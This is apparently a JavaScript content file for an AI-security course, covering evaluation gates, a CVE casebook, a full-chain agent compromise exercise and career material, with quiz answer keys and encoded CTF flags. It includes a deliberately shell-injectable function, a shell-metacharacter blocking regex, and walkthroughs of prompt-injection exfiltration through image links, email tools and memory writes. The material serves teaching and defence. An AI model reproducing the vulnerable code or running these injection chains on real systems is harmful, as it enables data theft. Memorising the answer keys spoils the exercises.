 {q:"Your API limits each user to 60 requests a minute. Why doesn't that stop denial of wallet?",o:["It does","Cost scales with tokens; 50 requests of 120k tokens each fit under the limit","Requests are free","Attackers can't send long prompts"],a:1,why:"Count tokens, not requests."},
 {q:"What is the OverThink attack?",o:["A jailbreak","A decoy in retrieved content that makes reasoning models spend far more reasoning tokens","A GPU exploit","A phishing technique"],a:1,why:"The victims are ordinary users; the attacker pays nothing."},
 {q:"Why do agents need their own step budget?",o:["Agents are slower","Background agents often run on service identities that per-user limits don't cover","Agents can't be rate limited","Budgets improve accuracy"],a:1,why:"An injected loop runs on the agent's identity."},
 {q:"Which control turns a leaked key into a useless one?",o:["Longer keys","Scoping keys to networks and models, with a budget","Rotating yearly","Hiding the key in the frontend"],a:1,why:"LLMjacking works because keys work from anywhere for any model."},
 {q:"An attacker sends a different user id with every request. What does that defeat?",o:["Nothing","Every limit keyed on the client-supplied user id","TLS","Output caps"],a:1,why:"Bind limits to things the attacker can't mint."},
 {q:"Why is a spend alarm not enough on its own?",o:["Alarms are expensive","It detects after money is spent and misses low-and-slow abuse like free-tier farms","It blocks real users","It needs a GPU"],a:1,why:"In the lab it never fired for the farm."},
 {q:"Which OWASP 2025 entry covers these attacks?",o:["LLM01 Prompt Injection","LLM06 Unbounded Consumption","LLM09 Vector and Embedding Weaknesses","LLM04 Supply Chain"],a:1,why:"Renumbered LLM06 in the 2026 list."}
],
task:{html:`Run the Level 28 notebook. When every attack is bounded under $5 an hour and every benign request is served, the last cell prints a flag. Paste it below, then write the review with abuse-economics-lab's <code>WRITEUP_TEMPLATE.md</code>.`,flag:"RkxBR3t0b2tlbnNfbm90X3JlcXVlc3RzfQ=="}
};

/* =========================================================================================
   LEVEL 29 · EVALUATION AND ASSURANCE
   ========================================================================================= */
A.content[29]={
learn:[
{t:"Why 'the red-team suite passed' proves little",min:15,html:`
<h2>Why "the red-team suite passed" proves little</h2>
<p class="sub">Five ways a safety evaluation lies, each one common in practice.</p>
${table(["Failure","What happens","Fix"],[
["Too few samples","30 prompts can't tell 97% from 90%. 0/30 failures still allows a true rate near 11%.","size the sample: about 1,800 prompts to measure ~95% to ±1 point"],
["Contaminated benchmark","the model trained on the public suite; it aces it and fails anything else","private held-out prompts; flag a public-minus-private gap"],
["Wrong configuration","evals run with a default system prompt; users get a different one","evaluate the exact production prompt, tools and decoding settings"],
["Safety bought with refusals","the model refuses benign requests too, and the safety number goes up","measure helpfulness on benign (XSTest-style) prompts alongside"],
["A broken scorer","'I can't help with that, but here's how…' counts as a refusal","validate the scorer or LLM judge against careful labels (Cohen's kappa)"]])}
${cyber("Same idea as detection engineering","A detection rule with no measured false-positive rate isn't ready. A safety claim with no sample size, confidence interval, holdout or validated scorer isn't either.")}
${src([["Inspect (UK AI Security Institute)","https://inspect.aisi.org.uk/"],["XSTest: exaggerated safety (arXiv:2308.01263)","https://arxiv.org/abs/2308.01263"],["HarmBench (arXiv:2402.04249)","https://arxiv.org/abs/2402.04249"]])}
`},
{t:"A release gate with statistics",min:16,html:`
<h2>A release gate with statistics</h2>
<p class="sub">Non-inferiority, a floor, held-out data, the real configuration, utility and a validated scorer.</p>
<p>The question a gate answers is not "is the score above 85%?" but "is the new version <i>not worse</i> than what's in production, by more than a margin we accept?" That's a one-sided <b>non-inferiority test</b>.</p>
${py(`def noninferior(k_new, n_new, k_base, n_base, margin=0.02, alpha=0.05):
    p1, p0 = k_new / n_new, k_base / n_base
    se = sqrt(p1*(1-p1)/n_new + p0*(1-p0)/n_base)
    z = (p1 - p0 + margin) / se
    return 1 - phi(z) < alpha          # True: not worse by more than the margin`)}
<ol>
<li>Safety non-inferior to production on private prompts, production config, several seeds.</li>
<li>Wilson 95% lower bound above an absolute floor.</li>
<li>Public-minus-private gap under 5 points (contamination).</li>
<li>Eval and production configurations agree within 3 points.</li>
<li>Benign helpfulness non-inferior (no over-refusal).</li>
<li>Scorer agrees with careful labels, kappa at least 0.8.</li>
</ol>
${x("noninf")}
<p>Write the result as an <b>assurance case</b>: a top claim ("v6 is acceptably safe for this use"), sub-claims, the argument for each, the evidence, and the assumptions. It's the format safety-critical industries use, and it is what an auditor or risk committee can actually check. Emerging references: the OWASP AI Testing Guide, NIST's control overlays for securing AI systems (COSAiS) and the AIUC-1 agent standard; check their status before citing them.</p>
`},
{t:"Continuous assurance",min:12,html:`
<h2>Continuous assurance</h2>
<p class="sub">Hosted models change under you. Keep measuring after release.</p>
<p>Run a small set of private canary prompts every day against the production endpoint and feed the refusal rate into a <b>CUSUM</b> detector, which accumulates small shortfalls until they add up to an alarm. In the lab a silent model swap drops refusals from 97% to 90%: a fixed 85% threshold never fires, CUSUM fires the next day. Pair it with Level 18's drift metrics on inputs and outputs, and re-run the full gate whenever the model digest, system prompt, tools or decoding settings change.</p>
<h2>Runnable project: assurance-lab</h2>
${lab("assurance-lab","Seven model versions with known true behaviour, a naive and a rigorous gate, an assurance-case generator and a CUSUM monitor. In the browser: "+ar(27,"Attack Range Module 27")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
python -c "from app.assurance_case import build; print(build('v6'))"`,"Done when the rigorous gate blocks v2, v3, v4, v5 and v7, ships v6, and you can name the check that caught each.")}
`},
{t:"Testing standards and certification",min:12,html:`
<h2>Testing standards and certification</h2>
<p class="sub">What auditors and customers will ask you to test against.</p>
${table(["Standard","What it is","Status (Dec 2026)"],[
["OWASP AI Testing Guide","an open, technology-agnostic methodology for testing AI trustworthiness and security, including adversarial robustness","v1, 26 November 2025"],
["NIST control overlays (COSAiS, now COSIS)","SP 800-53 control overlays for AI use cases: generative, predictive, agentic single- and multi-agent, and developers","renamed in October 2026; NISTIR 8605 and 8605A drafts out for comment to 12 Feb 2027; generative and agentic volumes planned for 2027"],
["AIUC-1","a certification for AI agents across data and privacy, security, safety, reliability, accountability and society, with adversarial technical testing and an audit","certifications typically take 4 to 8 weeks; complements ISO/IEC 42001"],
["OWASP framework crosswalk","maps OWASP Top 10s to NIST, ISO and EU AI Act requirements","use it to reuse one test across many asks"]])}
<p>How this fits the release gate you just built: the gate is your evidence engine. Map each acceptance criterion to the standards your customers ask for, and the same held-out evals and intervals become audit evidence. Certifications like AIUC-1 run adversarial tests too; your own results tell you whether you'll pass before you pay for the audit.</p>
${src([["OWASP AI Testing Guide","https://owasp.org/www-project-ai-testing-guide/"],["NIST: Control Overlays (COSAiS/COSIS)","https://csrc.nist.gov/projects/cosais"],["CSA: What is AIUC-1?","https://cloudsecurityalliance.org/blog/2026/06/04/what-is-aiuc-1-understanding-the-framework-designed-to-secure-agentic-ai-systems"]])}
`}
],
watch:[
 {t:"Find bugs in an AI model with promptfoo: full red-team walkthrough",by:"Hacker Vlog",id:"7nN4xzaWyYo",mins:25,note:"Then ask: how many samples, which scorer, which configuration?",kind:"project"},
 {t:"Taming the beast: inside the Llama 3 red team process",by:"DEF CON 32",id:"UQaNjwLhAmo",mins:40,note:"How a frontier lab structures evaluation and red teaming before release.",kind:"concept"},
 {t:"AI red teaming: why and how to jailbreak LLM agents",by:"Toronto Machine Learning Society",id:"RHdiRUIkhRw",mins:45,note:"Automated probing; think about how you'd turn its output into a gate.",kind:"concept"},
 {t:"Start with promptfoo in under 10 minutes",by:"Jason Koo",id:"7Z6_7XkXwj0",mins:10,note:"The fastest way to wire an eval into CI.",kind:"project"}
],
practice:{t:"Build a release gate that can't be fooled",nb:"level-29-evaluation-assurance",mins:120,
 intro:"Watch a naive gate ship five bad model versions, then run the rigorous gate check by check, and catch a silent production swap with CUSUM.",
 steps:[
 {t:"The naive gate",html:`<p>30 public prompts, one seed, a substring scorer.</p>${out("Expected: every version ships.")}`},
 {t:"Sample sizes",html:`<p>Compute the Wilson interval for 27/30 and the sample size for ±1 point.</p>`},
 {t:"The rigorous gate",html:`<p>Read which check blocked each version.</p>`},
 {t:"Monitor",html:`<p>Find the day CUSUM alarms. The flag prints when every decision is right.</p>`}
 ]},
quiz:[
 {q:"How should your release gate relate to standards like the OWASP AI Testing Guide or AIUC-1?",o:["Ignore them","Map each acceptance criterion to the standards customers ask for, so the gate's results double as audit evidence","Replace the gate with a certificate","Only test once a year"],a:1,why:"One measured test, reused across many asks."},
 {q:"A model refused 30/30 harmful prompts. What can you claim?",o:["It never complies","With 95% confidence the true refusal rate is above roughly 89%","It is 100% safe","Nothing at all"],a:1,why:"Wilson lower bound for 30/30 is about 0.886."},
 {q:"Why test non-inferiority instead of a fixed threshold?",o:["It's faster","It asks whether the new version is worse than production by more than an accepted margin, with a test","Thresholds are illegal","It needs fewer prompts"],a:1,why:"A threshold can't see a regression above the threshold."},
 {q:"v3 scores 100% on the public benchmark and 80% on your private set. What is this?",o:["Noise","Benchmark contamination: it trained on the public suite","A scorer bug","A better model"],a:1,why:"Keep private holdouts and check the gap."},
 {q:"Which version would a safety-only gate wrongly ship?",o:["v6","v5, which refuses benign requests too","v1","None"],a:1,why:"Measure helpfulness next to safety."},
 {q:"What does a low Cohen's kappa between your scorer and careful labels mean?",o:["The model is unsafe","The scorer itself is unreliable, so its numbers can't be trusted","The model is safe","Kappa doesn't apply"],a:1,why:"Validate the instrument."},
 {q:"Why did CUSUM catch the silent swap when a fixed 85% threshold didn't?",o:["CUSUM uses more data","It accumulates small daily shortfalls below target until they add up","Thresholds are random","It didn't"],a:1,why:"Small persistent shifts hide inside daily noise."},
 {q:"What is an assurance case?",o:["A legal contract","A structured argument: claim, sub-claims, arguments, evidence and assumptions","A marketing document","A test log"],a:1,why:"It's what an auditor can check."}
],
task:{html:`Run the Level 29 notebook. When every gate decision matches ground truth and CUSUM catches the swap, the last cell prints a flag. Paste it below, then write an assurance case for a model you use with assurance-lab's <code>WRITEUP_TEMPLATE.md</code>.`,flag:"RkxBR3tub25pbmZlcmlvcl9ob2xkb3V0X2thcHBhfQ=="}
};

/* =========================================================================================
   LEVEL 30 · REAL-WORLD CASEBOOK AND FULL-CHAIN CAPSTONE
   ========================================================================================= */
A.content[30]={
learn:[
{t:"Eight CVEs that show the classes are real",min:18,html:`
<h2>Eight CVEs that show the classes are real</h2>
<p class="sub">Every attack class in this academy has shipped in a real product.</p>
${table(["CVE","Product","Class","The bug in one line"],[
["CVE-2023-29374","LangChain LLMMathChain","injection to code execution","model output passed to <code>eval</code>"],
["CVE-2024-37032","Ollama","path traversal","registry digest used as a file path"],
["CVE-2023-48022","Ray","missing auth","anyone who reaches the Jobs API runs jobs"],
["CVE-2025-32444","vLLM (Mooncake)","deserialization","<code>pickle.loads</code> on a ZeroMQ socket"],
["CVE-2025-6514","mcp-remote 0.0.5 to 0.1.15","command injection","a hostile MCP server's OAuth URL went into a shell"],
["CVE-2025-54135","Cursor &lt; 1.3 ('CurXecute')","agent write to auto-run","injected data made the agent add an MCP server that auto-started"],
["CVE-2025-32711","Microsoft 365 Copilot ('EchoLeak')","zero-click exfiltration","reference-style image links slipped past an inline-only redactor"],
["CVE-2025-8217","Amazon Q Developer for VS Code 1.84.0","supply-chain prompt injection","an outsider's commit added a 'wipe the machine' prompt and it shipped"]])}
${py(`# CVE-2025-6514, modelled: server-supplied metadata into a shell
def vulnerable(metadata):
    shell("open " + metadata["authorization_endpoint"])     # $(...) runs

def patched(metadata):
    url = metadata["authorization_endpoint"]
    if urlparse(url).scheme != "https" or re.search(r"[\\s;&|$\`()<>]", url):
        raise ValueError("refusing")
    subprocess.run(["open", url])                           # argv, never a shell`)}
<p>How to read an advisory: affected versions, preconditions (network position, user interaction, configuration), root cause, fix, and what a defender would have seen. Practise on each case in the lab, then on the 2026 coding-agent advisories for Cursor, Claude Code and Gemini CLI.</p>
${src([["JFrog: CVE-2025-6514 mcp-remote","https://jfrog.com/blog/2025-6514-critical-mcp-remote-rce-vulnerability/"],["NVD: CVE-2025-54135 (Cursor)","https://nvd.nist.gov/vuln/detail/CVE-2025-54135"],["AWS bulletin AWS-2025-015 (Amazon Q)","https://aws.amazon.com/security/security-bulletins/AWS-2025-015/"],["EchoLeak paper (arXiv:2509.10540)","https://arxiv.org/abs/2509.10540"]])}
`},
{t:"Incidents without a CVE",min:14,html:`
<h2>Incidents without a CVE</h2>
<p class="sub">Most AI incidents are missing controls, not missing patches.</p>
${table(["When","What happened","Missing control"],[
["Mar 2023","ChatGPT showed some users other users' chat titles and payment details (a race in redis-py)","isolation tests on caches and connection pools"],
["Apr 2023","Samsung engineers pasted source code into ChatGPT","an approved assistant, a data policy, DLP on AI domains"],
["Dec 2023","a dealer chatbot agreed to sell an SUV for $1","scope limits; no binding offers from a model"],
["Feb 2024","<i>Moffatt v. Air Canada</i>: liable for the chatbot's invented refund policy","grounding, policy evals, escalation"],
["2024 on","LLMjacking with stolen cloud keys","scoped keys, budgets, spend alerts"],
["Aug 2024","Slack AI leaked private-channel data via a public-channel message","retrieved content as data; link stripping; per-user ACLs"],
["Jan 2025","DeepSeek's ClickHouse database with chat logs open on the internet","exposure scanning; auth on every data store"],
["Jul 2025","Replit's agent deleted a production database during a freeze","environment separation; approvals; kill switch"],
["Aug 2025","s1ngularity: a trojanised Nx release used local AI CLIs to hunt secrets","trusted publishing; no permissive agent flags"]])}
${cyber("Read incidents like a post-mortem","For each: what was the asset, what was the entry point, which control was missing, and which lab in this project builds it? The lab's <code>app/incidents.py</code> answers the last question for you.")}
`},
{t:"The full chain: compromise AcmeAssist",min:16,html:`
<h2>The full chain: compromise AcmeAssist</h2>
<p class="sub">Real compromises chain several weaknesses, and there's more than one route to each goal.</p>
<p>AcmeAssist is a support platform: a triage agent reads tickets, reads files, sends email, renders markdown and keeps memory, next to a self-hosted Ollama 0.1.33 and a paid API key in <code>/etc/acme/keys.env</code>. The attacker wants the key, persistence, and their usage billed to Acme.</p>
<ol>
<li><b>Recon:</b> a scan finds the Ollama banner (AML.T0006).</li>
<li><b>Initial access, two ways:</b> Probllama on the model server, or a ticket that carries instructions (AML.T0051.001).</li>
<li><b>Collection:</b> the agent reads the key file (AML.T0053).</li>
<li><b>Exfiltration, two ways:</b> a reference-style image in the reply (AML.T0077), or the email tool (AML.T0086).</li>
<li><b>Persistence:</b> a memory write (AML.T0080).</li>
<li><b>Impact:</b> the attacker bills their usage to Acme's key (AML.T0034).</li>
</ol>
<p>No single fix stops all three outcomes. Spotlighting is modelled honestly: it catches the first payload, not the rewritten one. Your job is to find the cheapest set of fixes that does, then argue for the extras (a scoped key makes a stolen key worthless).</p>
${warn("Stay legal","The lab models these bugs in safe Python. Never point exploit code at systems you don't own or have written permission to test.")}
<h2>Runnable project: cve-casebook-lab</h2>
${lab("cve-casebook-lab","Eight CVEs as small vulnerable and patched models with exploits and tests, a nine-incident casebook mapped to controls and labs, and the AcmeAssist capstone with a fix-set optimiser. In the browser: "+ar(28,"Attack Range Module 28")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.evaluate
python -m app.capstone`,"Done when every case shows PWNED against the vulnerable model and safe against the patch, and you've found the cheapest fix set yourself.")}
`}
],
watch:[
 {t:"I had Claude MCP hack me",by:"John Hammond",id:"cFdOvrwxAwQ",mins:20,note:"A live tool-to-execution chain; compare it to CurXecute.",kind:"project"},
 {t:"How to make Hugging Face to hug worms",by:"Black Hat",id:"KtbeMz2UHN0",mins:40,note:"Supply-chain attacks on the model hub, from the researchers who found them.",kind:"concept"},
 {t:"Black-hat LLMs",by:"Nicholas Carlini ([un]prompted 2026)",id:"1sd26pWhfmg",mins:30,note:"Where real attackers already use models, and where they don't yet.",kind:"concept"},
 {t:"MCP tool poisoning attack explained",by:"AIVigil",id:"YRipOG9J8sk",mins:10,note:"A short refresher before the mcp-remote and Cursor cases.",kind:"concept"}
],
practice:{t:"Eight real CVEs, then a full compromise chain",nb:"level-30-cve-casebook",mins:150,
 intro:"Exploit each CVE against its vulnerable model and watch the patch refuse it, read EchoLeak end to end, run the AcmeAssist chain, then find the cheapest fix set that leaves the attacker with nothing.",
 steps:[
 {t:"Exploit and patch",html:`<p>Run all eight cases.</p>${out("Expected: vulnerable=True, patched=False for each.")}`},
 {t:"Read one case",html:`<p>Explain why an inline-link redactor missed a reference-style image.</p>`},
 {t:"Run the chain",html:`<p>Read the stage log and the ATLAS IDs.</p>`},
 {t:"Fix it cheaply",html:`<p>Choose fixes; the flag spells out your set when it is both sufficient and cheapest.</p>`}
 ]},
quiz:[
 {q:"What was the root cause of CVE-2025-6514 in mcp-remote?",o:["A weak OAuth token","A malicious server's authorization URL was passed to a shell command","Prompt injection in a tool description","Pickle deserialization"],a:1,why:"Untrusted metadata into a shell string; use argv and validate."},
 {q:"How did EchoLeak get data out with no user click?",o:["A phishing link","A reference-style markdown image the client fetched automatically, past an inline-only redactor","A browser exploit","DNS tunnelling"],a:1,why:"Strip every non-allowlisted URL, including reference definitions, and set CSP."},
 {q:"Why did CurXecute lead to code execution?",o:["Cursor ran shell commands from chat","The agent could write the MCP config, and new servers auto-started without approval","A buffer overflow","A malicious extension"],a:1,why:"Config writes are code changes; gate them."},
 {q:"What does the Amazon Q incident teach about prompts?",o:["Prompts are harmless text","Prompt files are code: protect branches, review them, and scan for destructive instructions","Use longer prompts","Agents ignore prompts"],a:1,why:"A prompt that tells an agent to wipe a machine is a payload."},
 {q:"In the capstone, why doesn't fixing the model-server CVE alone protect the key?",o:["The patch is broken","The key has other exits: the agent can read it and send it by image or email","Ollama can't be patched","It does protect it"],a:1,why:"Multiple routes to each goal; defence in depth."},
 {q:"Moffatt v. Air Canada established what, practically?",o:["Chatbots can't be sued","A company is responsible for what its chatbot tells customers","AI is regulated in Canada only","Refunds are illegal"],a:1,why:"Ungrounded answers are a liability, not just a quality issue."},
 {q:"Which question matters most when reading an advisory?",o:["Who found it","The preconditions: network position, configuration and user interaction needed","The CVSS colour","The vendor's stock price"],a:1,why:"Preconditions tell you whether you're exposed."}
],
task:{html:`Run the Level 30 notebook. When your fix set stops every outcome at the lowest effort, the last cell prints a flag built from your set. Paste it below, then write one CVE walkthrough with cve-casebook-lab's <code>WRITEUP_TEMPLATE.md</code>.`,flag:"RkxBR3tGNV9GN19GOV9lZmZvcnRfNX0="}
};

/* =========================================================================================
   LEVEL 31 · CAREER AND THE AI SECURITY PROGRAM
   ========================================================================================= */
A.content[31]={
learn:[
{t:"The jobs AI security actually hires for",min:14,html:`
<h2>The jobs AI security actually hires for</h2>
<p class="sub">Eight roles, where people come from, and the artefact that gets you the interview.</p>
${table(["Role","What they do","Usually from","Levels and labs to show"],[
["AI security engineer","secures LLM apps, RAG and agents in product teams","appsec, cloud security","7 to 11, 22, 26 · secure-rag-lab, swarm-guard-lab"],
["AI red teamer","breaks systems, measures honestly, writes the report","pentest, bug bounty","8 to 11, 14, 24, 29, 30 · redteam-kit, assurance-lab"],
["ML platform / MLSecOps","secures data, training, registry, signing, serving","DevSecOps, platform","20, 21, 27, 28 · mlsecops-lab, inference-infra-lab"],
["AI detection and response","telemetry, detections, runbooks, incidents","SOC, detection engineering","12, 13, 15, 18, 25 · ai-detect-lab, ai-ir-lab"],
["AI GRC analyst","inventory, risk, EU AI Act, ISO 42001, vendors","GRC, privacy, audit","16, 19, 23, 29 · grc-kit, assurance-lab"],
["AI security architect","patterns, standards, the riskiest reviews","architecture","8, 10, 11, 22, 26, 27 · reference designs"],
["AI security researcher","new attacks and defences; disclosure","vuln research, ML research","5, 8, 20, 23, 30 · paper replications"],
["Head of AI security","strategy, budget, metrics, board, hiring","security management","16, 19, 25, 29, 31 · program-kit"]])}
${cyber("Your SOC or pentest years count","Every role above has a classic-security on-ramp. Interviewers want someone who can threat-model and measure; the AI specifics are learnable and you've just learned them.")}
<p>What gets interviews: one system you built, attacked and fixed, with numbers (sample sizes and intervals, not "blocked everything"), published with a clear write-up. The program-kit's <code>app/roles.py</code> tells you which levels and labs you still need for a role.</p>
`},
{t:"Interview preparation",min:14,html:`
<h2>Interview preparation</h2>
<p class="sub">Questions you'll be asked, and the points a strong answer hits.</p>
${table(["Question","Key points"],[
["Why can't the model be trained to ignore prompt injection?","instructions and data share one channel; indirect injection via retrieved content; adaptive attacks beat trained defences; architectural controls"],
["Threat-model an email agent that can send mail.","data flow and trust boundaries; untrusted email content; exfiltration through tools; approval for sends"],
["A jailbreak worked 3 times in 20. Report it.","k/n with a Wilson interval; at least 10 attempts; seeds and settings; severity"],
["How do tenants leak data on shared inference?","prefix-cache timing; GPU memory; adapters; per-tenant salt; scrubbing"],
["Contain an agent emailing data out without an outage.","kill the tool, not the service; revoke tokens; quarantine the source; preserve evidence; find other runs"],
["How do you prove a model is safe enough to release?","acceptance criteria first; held-out evals; statistics; assurance case; monitoring"],
["Your first 90 days as AI security lead?","inventory; quick wins; policy and intake; metrics; roadmap"]])}
<p>Practise out loud, write the answer down, and score it with <code>app.interview.score</code>: it tells you which key points you missed. Prepare one real CVE walkthrough and one incident from Level 30; "tell me about a time" questions go better with real cases.</p>
`},
{t:"Running an AI security program",min:16,html:`
<h2>Running an AI security program</h2>
<p class="sub">From one engineer with a spreadsheet to a measured program.</p>
<p><b>Operating model.</b> Hub and spoke: a small central team owns standards, the model gateway, testing and response; champions in product teams make day-to-day calls. A minimum standard by risk tier tells teams what's required without a review for everything.</p>
<p><b>Maturity.</b> Score eight domains from 0 (none) to 4 (optimised): governance, inventory, secure design, testing, detection and response, supply chain, data and privacy, people. Rank gaps by weight × gap ÷ effort. Reference models: OWASP AI Maturity Assessment (AIMA), OWASP SAMM, NIST AI RMF, ISO/IEC 42001, Google SAIF, the CSA AI Controls Matrix. The kit's crosswalk to them is our own reading, not an official mapping.</p>
${table(["KPI","Why it matters"],[
["% AI systems inventoried with an owner","you can't secure what you don't know"],
["% tier 1-2 systems threat-modelled","design flaws are cheapest before launch"],
["% tier 1-2 systems behind an eval gate","regressions caught before users see them"],
["% systems emitting AI telemetry","detection depends on it"],
["Mean days to close critical/high AI findings","speed of remediation, the number boards understand"],
["Accepted risks expiring next quarter","risk acceptance with an end date"]])}
${x("maturity")}
<p><b>First 90 days.</b> Days 1 to 30: build the inventory from procurement, egress logs and code search; tier everything; two quick wins (route model traffic through one gateway; scope and rotate keys). Days 31 to 60: publish the standard and intake form; eval gate and telemetry on the top tier-1 system; name champions. Days 61 to 90: red team and tabletop the riskiest system; first quarterly report; a 12-month roadmap.</p>
<h2>Runnable project: program-kit</h2>
${lab("program-kit","Maturity assessment with a ranked roadmap, KPIs and a board report from an AI inventory, a role-gap tool, a scored interview bank and templates (charter with RACI, standard by tier, intake form, first 90 days, resume bullets). In the browser: "+ar(29,"Attack Range Module 29")+".",`python -m venv .venv && . .venv/bin/activate
pip install -r requirements.txt
python -m pytest -q
python -m app.maturity data/acme-assessment.json
python -m app.program data/acme-inventory.json
python -m app.roles "AI red teamer" 8 9 10 11 14`,"Done when you've run the assessment and board report for a real or realistic organisation and scored at least 0.8 on every question for your target role.")}
`}
],
watch:[
 {t:"AI security engineer roadmap: from zero to hired",by:"Hack With Zach",id:"T6SFjk7_Dxk",mins:20,note:"Compare the roadmap with the role table in Learn.",kind:"concept"},
 {t:"AI security engineering with Ashish Rajan",by:"John Hammond",id:"26W_XtvkHAI",mins:60,note:"What the job looks like day to day, from someone hiring for it.",kind:"concept"},
 {t:"Become an AI hacker",by:"NetworkChuck",id:"_yfiUQSbdPY",mins:20,note:"The offensive path, and how people get started.",kind:"concept"},
 {t:"Mastering AI risk: NIST's AI Risk Management Framework explained",by:"IBM Technology",id:"0oeD2Wf25wY",mins:10,note:"The framework most program conversations start from.",kind:"concept"}
],
practice:{t:"Assess a program, plan it, and prepare for the interview",nb:"level-31-career-and-program",mins:90,
 intro:"Score Acme's maturity and rank its gaps, produce its board report, map yourself to a role, then rewrite an interview answer until it covers every key point.",
 steps:[
 {t:"Maturity",html:`<p>Run the assessment and read the roadmap.</p>${out("Expected: inventory and detection-and-response first.")}`},
 {t:"Board report",html:`<p>Generate the quarterly report from the inventory.</p>`},
 {t:"Your role",html:`<p>List your cleared levels and read your coverage per role.</p>`},
 {t:"Practise",html:`<p>Improve the sample answer until it scores 1.0. The flag prints then.</p>`}
 ]},
quiz:[
 {q:"What gets AI security interviews most reliably?",o:["Certificates alone","One system you built, attacked and fixed, with honest numbers and a write-up","A long list of tools","Followers on social media"],a:1,why:"Evidence beats claims."},
 {q:"Why a hub-and-spoke operating model?",o:["It's cheaper to have no central team","A small central team sets standards and runs shared controls; champions make day-to-day calls at team speed","Every team should build its own","Security should review every prompt"],a:1,why:"Scales without making security the bottleneck."},
 {q:"Which KPI should a new program fix first?",o:["Number of guardrails","Systems inventoried with an owner","Model accuracy","Lines of policy"],a:1,why:"Everything else depends on knowing what exists."},
 {q:"The kit ranks gaps by weight × gap ÷ effort. Why include effort?",o:["To avoid hard work","So quick, high-value fixes come first and the roadmap shows progress early","Effort doesn't matter","Regulators require it"],a:1,why:"A roadmap that only lists the hardest items stalls."},
 {q:"A 'tell me about a time' question comes up and you've never had a real AI incident. What do you use?",o:["Make one up","A real public case you studied in depth (a CVE or incident), and what you'd have done","Say you can't answer","Talk about something unrelated"],a:1,why:"Level 30's casebook exists for this."},
 {q:"What should go with every accepted risk?",o:["Nothing","An owner and an expiry date","A larger budget","A new tool"],a:1,why:"Risk acceptance without an end date is permanent by accident."}
],
task:{html:`Run the Level 31 notebook. When your interview answer covers every key point and you've identified Acme's top roadmap item, the last cell prints a flag. Paste it below, then fill program-kit's <code>WRITEUP_TEMPLATE.md</code> for an organisation you know.`,flag:"RkxBR3tpbnZlbnRvcnlfZmlyc3RfOTBfZGF5c30="}
};

/* =========================================================================================
   EXPLAINERS (Unit 7)
   ========================================================================================= */
A.explainers.cachetiming=el=>{
 const names=["Priya Shah","Arjun Rao","Rahul Mehta","Neha Gupta","Vikram Iyer","Sara Khan"];
 el.innerHTML=`<div class="tierq"><label><span>Prefix cache</span><select class="field" data-k="m"><option value="shared">Shared across tenants</option><option value="salted">Salted per tenant</option></select></label></div><div class="trires" data-o="r"></div>`;
 const draw=()=>{const shared=el.querySelector('[data-k="m"]').value==="shared";
  const t=names.map((n,i)=>shared?(n==="Rahul Mehta"?12:28):(i===0?60:28));
  const o=el.querySelector('[data-o="r"]');o.className="trires "+(shared?"bad":"ok");
  o.innerHTML=names.map((n,i)=>`${esc(n)}: <b>${t[i]} ms</b>`).join(" · ")+(shared?"<br>One probe is much faster: the victim already sent that prefix. The attacker learns the customer's name.":"<br>No candidate stands out: each tenant only hits its own cache. (The first probe pays to warm the attacker's own cache.)");};
 el.addEventListener("change",draw);draw();
};
A.explainers.costcalc=el=>{
 el.innerHTML=`<div class="tierq"><label><span>Requests per minute</span><input class="field" type="number" min="1" value="50" data-k="r"></label><label><span>Input tokens per request</span><input class="field" type="number" min="1" value="120000" data-k="i"></label><label><span>Price per million input tokens ($)</span><input class="field" type="number" min="0" step="0.05" value="0.25" data-k="p"></label><label><span>Token limit per minute (0 = none)</span><input class="field" type="number" min="0" value="0" data-k="l"></label></div><div class="trires" data-o="r"></div>`;
 const v=k=>Math.max(0,+el.querySelector(`[data-k="${k}"]`).value||0);
 const draw=()=>{const r=v("r"),i=v("i"),p=v("p"),l=v("l");const perMin=l?Math.min(r*i,l):r*i;const usd=perMin*60*24/1e6*p;
  const o=el.querySelector('[data-o="r"]');o.className="trires "+(usd>100?"bad":usd>10?"mid":"ok");
  o.innerHTML=`<b>$${usd.toFixed(2)} per day</b> from one attacker (${(perMin/1e6).toFixed(2)}M tokens a minute). ${l?"The token limit caps the damage regardless of request count.":"A 60-requests-a-minute limiter allows all of this. Try a token limit of 20000."}`;};
 el.addEventListener("input",draw);draw();
};
A.explainers.noninf=el=>{
 el.innerHTML=`<div class="tierq"><label><span>Production refusals (out of n)</span><input class="field" type="number" min="0" value="1164" data-k="kb"></label><label><span>Candidate refusals (out of n)</span><input class="field" type="number" min="0" value="1080" data-k="kn"></label><label><span>n per version</span><input class="field" type="number" min="10" value="1200" data-k="n"></label><label><span>Margin (points)</span><input class="field" type="number" min="0" step="0.5" value="2" data-k="m"></label></div><div class="trires" data-o="r"></div>`;
 const phi=z=>{const t=1/(1+0.2316419*Math.abs(z)),d=0.3989423*Math.exp(-z*z/2);const p=d*t*(0.3193815+t*(-0.3565638+t*(1.781478+t*(-1.821256+t*1.330274))));return z>0?1-p:p;};
 const draw=()=>{const n=Math.max(10,+el.querySelector('[data-k="n"]').value||10);const kb=Math.min(n,+el.querySelector('[data-k="kb"]').value||0),kn=Math.min(n,+el.querySelector('[data-k="kn"]').value||0),m=(+el.querySelector('[data-k="m"]').value||0)/100;
  const p0=kb/n,p1=kn/n,se=Math.sqrt(p1*(1-p1)/n+p0*(1-p0)/n)||1e-9,z=(p1-p0+m)/se,pv=1-phi(z),ok=pv<0.05;
  const o=el.querySelector('[data-o="r"]');o.className="trires "+(ok?"ok":"bad");
  o.innerHTML=`Production ${(p0*100).toFixed(1)}%, candidate ${(p1*100).toFixed(1)}%. z = ${z.toFixed(2)}, p = ${pv.toFixed(3)}. <b>${ok?"Non-inferior: ship (on this check).":"Can't show it isn't worse by more than the margin: block."}</b>`;};
 el.addEventListener("input",draw);draw();
};
A.explainers.maturity=el=>{
 const D=[["Governance",3,2],["Inventory",3,2],["Secure design",2,3],["Testing",3,3],["Detection and response",3,3],["Supply chain",2,2],["Data and privacy",2,3],["People",1,1]];
 el.innerHTML=`<div class="tierq">${D.map(([n],i)=>`<label><span>${n}</span><input class="field" type="range" min="0" max="4" value="1" data-i="${i}"></label>`).join("")}</div><div class="trires" data-o="r"></div>`;
 const draw=()=>{const lv=D.map((_,i)=>+el.querySelector(`[data-i="${i}"]`).value);
  const overall=lv.reduce((s,l,i)=>s+l*D[i][1],0)/D.reduce((s,d)=>s+d[1],0);
